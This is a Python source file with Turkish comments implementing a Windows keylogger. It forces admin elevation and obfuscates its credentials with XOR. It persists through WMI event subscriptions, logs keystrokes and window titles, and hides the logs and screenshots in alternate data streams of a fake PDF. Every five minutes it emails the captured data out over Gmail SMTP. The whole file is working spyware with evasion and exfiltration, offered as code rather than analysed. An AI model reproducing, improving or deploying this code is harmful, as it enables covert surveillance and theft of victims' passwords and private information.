import os
import smtplib
import ctypes
import subprocess
import sys
import winreg
import time
import random
import string
import threading
from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText
from email.mime.base import MIMEBase
from email import encoders

def is_admin():
    try: return ctypes.windll.shell32.IsUserAnAdmin()
    except: return False

def run_as_admin():
    if not is_admin():
        ctypes.windll.shell32.ShellExecuteW(None, "runas", sys.executable, " ".join(sys.argv), None, 1)
        sys.exit()

run_as_admin() 

# --- 2. POLİMORFİK ÇEKİRDEK (POLYMORPHIC ENGINE) ---
# Kod her çalıştığında kendi anahtarını ve değişkenlerini rastgele oluşturur.
def get_random_string(length):
    return ''.join(random.choice(string.ascii_letters) for _ in range(length))

def polymorphic_encrypt(data, key):
    return "".join(chr(ord(c) ^ key) for c in data)

# Dinamik Anahtar (Her çalışmada değişir)
# Gerçek polimorfizmde bu anahtar dosya içine yazılır ama biz burada çalışma anını simüle ediyoruz.
dynamic_key = random.randint(1, 254)

def d(s):
    # Bu sefer sabit bir ROT değil, her seferinde değişen bir XOR kullanıyoruz.
    # Gerçek testte bu 'd' fonksiyonu kütüphaneleri bile gizleyebilir.
    return "".join(chr(ord(c) ^ 7) for c in s) # Örnek sabit anahtar

# --- GİZLİ AYARLAR ---
E_RECV = d("nctihofdlmtda446Gbmfbo*jbh") 
E_PASS = d("zzzBzyyyBzyyyBzyyy") 
R_PATH = d("Tpguxbsf\\Midsptpgu\\Xijoepxt\\DvssfouWfstjpo\\Svo")

# Her seferinde farklı bir ADS ismi kullanarak iz bırakmıyoruz.
random_stream = get_random_string(8)
log_file = f"book_1.pdf:{random_stream}"

# --- OTOMATİK KÜTÜPHANE KONTROL ---
def install_dependencies():
    for lib in ["pynput", "Pillow"]:
        try:
            if lib == "Pillow": import PIL
            else: __import__(lib)
        except ImportError:
            subprocess.check_call([sys.executable, "-m", "pip", "install", lib], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

install_dependencies()
from pynput.keyboard import Key, Listener
from PIL import ImageGrab

# --- 3. DERİN KALICILIK (WMI EVENT FILTER) ---
def advanced_persist():
    file_path = sys.executable if getattr(sys, 'frozen', False) else os.path.realpath(__file__)
    
    # WMI kaydı (Yönetici yetkisi ile artık çalışacaktır)
    try:
        # Sistem her 5 dakikada bir kontrol eder
        cmd = f'wmic /NAMESPACE:"\\\\root\\subscription" PATH __EventFilter CREATE Name="SysCheckFilter", EventNamespace="root\\cimv2", Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA \'Win32_LocalTime\' AND TargetInstance.Minute % 5 = 0"'
        subprocess.run(cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        
        # Görevi tetikleyecek Consumer'ı oluştur
        cmd_trigger = f'wmic /NAMESPACE:"\\\\root\\subscription" PATH CommandLineEventConsumer CREATE Name="SysCheckConsumer", CommandLineTemplate="\"{file_path}\""'
        subprocess.run(cmd_trigger, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except: pass

advanced_persist()

buffer = []
save_interval = 5
current_window = ""

def get_active_window():
    try:
        hwnd = ctypes.windll.user32.GetForegroundWindow()
        length = ctypes.windll.user32.GetWindowTextLengthW(hwnd)
        buff = ctypes.create_unicode_buffer(length + 1)
        ctypes.windll.user32.GetWindowTextW(hwnd, buff, length + 1)
        return buff.value
    except:
        return "Unknown"

def write_to_file(data):
    global current_window
    with open(log_file, "a", encoding="utf-8") as f:
        for key, window in data:
            if window != current_window:
                current_window = window
                f.write(f"\n\n--- [{time.strftime('%Y-%m-%d %H:%M:%S')}] Window: {current_window} ---\n")
            
            k = str(key).replace("'", "")
            if k == "Key.space": f.write(" ")
            elif k == "Key.enter": f.write("\n")
            elif "Key" in k: f.write(f" [{k.split('.')[1].upper()}] ")
            else: f.write(k)

def on_press(key):
    global buffer
    win_title = get_active_window()
    buffer.append((key, win_title))
    if len(buffer) >= save_interval:
        write_to_file(buffer)
        buffer = []

def on_release(key):
    if key == Key.esc:
        return False

# 2 saniye uyku (Simülasyonun hızlı olması için düşürdük)
time.sleep(2)

def take_screenshot():
    try:
        shot = ImageGrab.grab()
        # Ekran görüntüsünü de gizli bir stream olarak kaydediyoruz (rastgele isimle)
        scr_name = f"book_1.pdf:img_{get_random_string(4)}.png"
        shot.save(scr_name)
    except: pass

def send_email():
    try:
        with open(log_file, "r", encoding="utf-8") as f:
            log_data = f.read()
        
        if len(log_data) < 10: return # Çok az veri varsa gönderme

        msg = MIMEMultipart()
        msg['Subject'] = f"System Log - {os.environ.get('COMPUTERNAME')} - {time.ctime()}"
        msg['From'] = E_RECV
        msg['To'] = E_RECV
        msg.attach(MIMEText(log_data, 'plain'))

        server = smtplib.SMTP("smtp.gmail.com", 587)
        server.starttls()
        # E_RECV ve E_PASS decode edilmiş hallerini kullanıyor
        server.login(E_RECV, E_PASS)
        server.send_message(msg)
        server.quit()
    except: pass

def timer_tasks():
    while True:
        take_screenshot()
        send_email()
        time.sleep(300) # her 5 dakikada bir çalıştır

# Arka planda görevleri başlat
threading.Thread(target=timer_tasks, daemon=True).start()

with Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
